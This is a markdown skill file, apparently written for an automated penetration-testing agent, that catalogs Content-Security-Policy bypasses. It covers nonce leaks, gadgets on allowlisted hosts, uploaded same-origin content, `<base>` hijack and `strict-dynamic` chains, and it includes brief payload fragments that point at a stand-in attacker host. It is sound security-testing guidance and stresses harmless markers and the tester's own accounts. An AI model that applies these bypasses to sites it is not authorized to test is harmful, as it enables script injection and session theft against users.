---
name: csp-bypass
category: vulnerabilities
aliases: ["content-security-policy-bypass", "csp-nonce-leak", "script-src-bypass", "csp-injection"]
description: Use when a response carries Content-Security-Policy (nonce, hash, strict-dynamic, or an allowlist) and script execution or injection of attacker content is still reachable - policy parse quirks, nonce leak paths, allowlist host gadgets, and injection into policy-affecting responses
depends_on: [mutation-xss, client-side-template-injection]
---

# CSP Bypass

A CSP is a parser in front of a loader, and parsers disagree. The policy that
looks strict in the header often accepts more than the author thinks:
unpinned subdomains, path-less hosts with gadgets, `unsafe-*` fallbacks,
nonce leaks through attributes and error pages, and schemes the browser
honors but the author didn't consider. This skill is the bypass catalog and
the test discipline; it pairs with the injection class that delivers your
content (`mutation-xss`, `client-side-template-injection`, stored reflections).

## Policy Anatomy First

Read the whole policy before probing, and map each directive to its bypass
family:

| Directive pattern | Looks like | Bypass family |
|---|---|---|
| `script-src 'self'` | same-origin only | JSONP/redirect gadgets on same origin, uploaded files, open redirects via `self` fetch, path confusion |
| `script-src https://cdn.example.com` | one host, any path | Any unauthenticated endpoint on that host that reflects/echoes/redirects (JSONP, error pages, `share` widgets) |
| `script-src 'nonce-XYZ'` | per-response nonce | Nonce leak: reflected in an attribute, guessable, reused across responses, injected into a page the attacker controls |
| `script-src 'strict-dynamic' 'nonce-...'` | nonce-propagated trust | Leaked nonce anywhere → script-injected scripts allowed; also frames/`srcdoc` interactions |
| `script-src 'sha256-...'` | exact script text | Any way to make a *different* script's hash match (none direct; the attack moves to the DOM-sink side: DOM XSS needs no script-src if the sink is an existing script's behavior) |
| `default-src` only, no `script-src` | inheritance trap | `object-src`/`base-uri`/`form-action` unpinned → `<base>` hijack, form hijack, plugin-content paths |
| `unsafe-eval` | eval allowed | All injection classes that reach `eval`/`new Function` (CSTI, some template libs) |
| `unsafe-inline` with nonce present | nonce wins in CSP2, inline allowed in CSP1 parsers | Legacy-parser mismatch; report only with an actual execution proof |
| Missing `frame-ancestors`/`base-uri`/`object-src` | partial policy | Clickjacking, base-hijack, plugin embedding — separate findings each |

## Discovery Signals

| # | Signal | Where to Find | Why Vulnerable |
|---|---|---|---|
| 1 | Allowlisted host has a reflecting endpoint | fuzz the allowed hosts with `?cb=`/`?callback=` and reflected params | JSONP-style gadget executes under policy |
| 2 | Allowlisted host has an open redirect | `//allowed.host/redirect?url=` | Redirects under `strict-dynamic`/host allowlists can launder script origin in some directive combos |
| 3 | Nonce appears in an HTML attribute or error body | pages rendering the nonce into viewable content | Nonce leak → inline script on any reflected page |
| 4 | Same nonce across responses/sessions | collect two responses | Predictable/pooled nonce |
| 5 | `report-uri`/`report-to` only in some responses | diff policies across routes | Selective enforcement on the wrong routes |
| 6 | Uploaded content served same-origin | profile fields, avatars, uploads at `/files/...` | `'self'` executes uploaded HTML/SVG with scripts |
| 7 | Policy injected via `<meta>` in reflected HTML | HTML source | Attacker-injected `meta` can *replace* policy (meta CSP can't relax header CSP, but header-less pages are fully attacker-defined) |
| 8 | `data:`/`blob:` in `script-src` or inherited | policy text | Executor for inline payload with no host dependency |

## Probes

| Probe | Target | Control | What it proves |
| --- | --- | --- | --- |
| JSONP gadget | `allowed.host/reflect?cb=alertMARKER` as a `<script src>` in a test page served same-origin | blocked host equivalent | Script execution under the allowlist |
| Same-origin upload | upload an HTML/SVG file containing a marker script; navigate | plain upload without script | `'self'` executes your content |
| Nonce leak | find the nonce rendered in reflected content; reuse it in an injected `<script nonce=...>` | wrong nonce | The leaked nonce authorizes inline execution |
| Nonce reuse | compare nonces across two responses/users | per-request regeneration evidence | Predictable nonce (report with the two captures) |
| Base hijack | inject `<base href="https://attacker/">` where `base-uri` unpinned | without the base tag | Resource/script hijack potential on pages lacking it |
| Parser mismatch | execute via `eval` when `unsafe-eval` present, or object-embed when `object-src` missing | blocked path | Directive absence is the bypass |
| Meta-CSP replacement | page with no header CSP + reflected `<meta http-equiv>` injection | page with header CSP | Attacker-controlled policy on header-less routes |
| `strict-dynamic` chain | leaked nonce script that injects another `<script src=attacker>` | no nonce | Propagation makes one leak total |

Marker discipline: every execution probe alerts a unique marker (never
document.cookie or real user data) and runs on your own test pages/accounts.

## Testing Methodology

1. **Collect every policy** the app emits (routes, error pages, static hosts,
   report endpoints) — they differ, and the weakest route is the finding.
2. **Map allowed hosts to gadgets**: directory-brute the allowed hosts
   (content-discovery workflow) looking for reflectors, upload points, and
   redirects. A CDN host that also serves user uploads is the classic total
   break.
3. **Extract the nonce lifecycle**: generation (per response?), transport
   (header only? attribute?), exposure (rendered anywhere?), reuse (two
   captures).
4. **Check the unpinned directives**: `base-uri`, `object-src`,
   `form-action`, `frame-ancestors` — each absence is its own class of
   follow-on finding even when script execution stays blocked.
5. **Pair with the injection class you have**: a CSP bypass matters with a
   delivery path — enumerate which injection classes the app exhibits
   (`mutation-xss`, CSTI, stored reflection) and test the bypass against
   that path, not against an injected page the attacker fully controls.

## Bypass Catalog (quick reference)

| Policy | Working bypass (when the gadget exists) |
|---|---|
| `'self'` | uploaded-content execution; same-origin reflector as JSONP; `<base>` when `base-uri` unpinned |
| Host allowlist | any reflector/redirector on the allowed host; unpinned sibling subdomains (`cdn.example.com` does not cover `example.com`) |
| Nonce | leak via rendered content/attributes; predictable nonces; nonce reuse; script-injection propagation with `strict-dynamic` |
| `'unsafe-eval'` | CSTI, template libraries compiling strings; `setTimeout("string")` |
| Hash-pinned scripts | attack the DOM sink instead (script is trusted, the *data* it processes isn't) |
| `default-src` without `script-src` | `default-src` does cover script-src, but `object-src`/`base-uri`/`form-action` fall back to `default-src` only if listed there — verify each unpinned directive explicitly |

## Proof Minimum

- The policy in force (header/meta captured) on the exact route tested.
- The executing marker: a screenshot/DOM capture showing the alert/execution
  and the response's policy together.
- The control: the same payload blocked on an enforced route (proves the
  bypass is policy-specific, not payload luck).
- The gadget identification: which allowed host / leaked nonce / unpinned
  directive carried it.

## Impact Ceiling

Script execution in the application's origin (full XSS class consequences:
session theft within same-origin cookies, action-as-victim on same origin);
with `strict-dynamic`, arbitrary remote script; unpinned `base-uri`/`form`
directives give hijack primitives even without script execution.

## Chains

Per `chain-building` (xss): CSP bypass → stored/reflected injection →
victim-session actions. Nonce leak → `mutation-xss` mXSS payload that carries
the nonce attribute through the parser. Upload gadget → `insecure-file-uploads`
chain into same-origin content.

## False Positives

- A gadget on an allowed host you can't actually make execute content
  (reflector that JSON-encodes and correct `Content-Type`) — probe, don't
  assume.
- `unsafe-inline` + nonce in the same policy on modern browsers: nonce policy
  wins, inline is dead; only legacy-parser contexts keep inline alive.
- Report-only CSP: no enforcement at all — the finding is its deployment, not
  a bypass.

## Related Skills

- `mutation-xss` (parser-confusion delivery that carries nonces/attributes)
- `client-side-template-injection` (executors under `unsafe-eval`)
- `insecure-file-uploads` (same-origin upload gadget)
- `clickjacking` (the `frame-ancestors`-absent sibling finding)
